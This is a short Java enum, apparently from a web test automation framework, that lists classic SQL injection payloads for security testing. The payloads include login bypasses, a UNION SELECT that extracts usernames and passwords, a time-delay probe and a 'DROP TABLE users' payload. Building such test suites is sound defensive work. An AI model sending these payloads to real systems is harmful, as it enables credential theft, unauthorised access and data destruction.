package com.web.automation.api.security.attack;

/** Classic SQL injection payloads. */
public enum SqlInjection implements SecurityAttack {

    CLASSIC_OR("' OR '1'='1"),
    COMMENT_BASED("admin'--"),
    UNION_SELECT("' UNION SELECT username,password FROM users--"),
    BOOLEAN_TRUE("' AND 1=1--"),
    BOOLEAN_FALSE("' AND 1=2--"),
    TIME_DELAY("'; WAITFOR DELAY '0:0:5'--"),
    DROP_TABLE("'; DROP TABLE users;--");

    private final String payload;

    SqlInjection(String payload) {
        this.payload = payload;
    }

    @Override
    public String payload() {
        return payload;
    }

    @Override
    public SecurityCategory category() {
        return SecurityCategory.SQL_INJECTION;
    }
}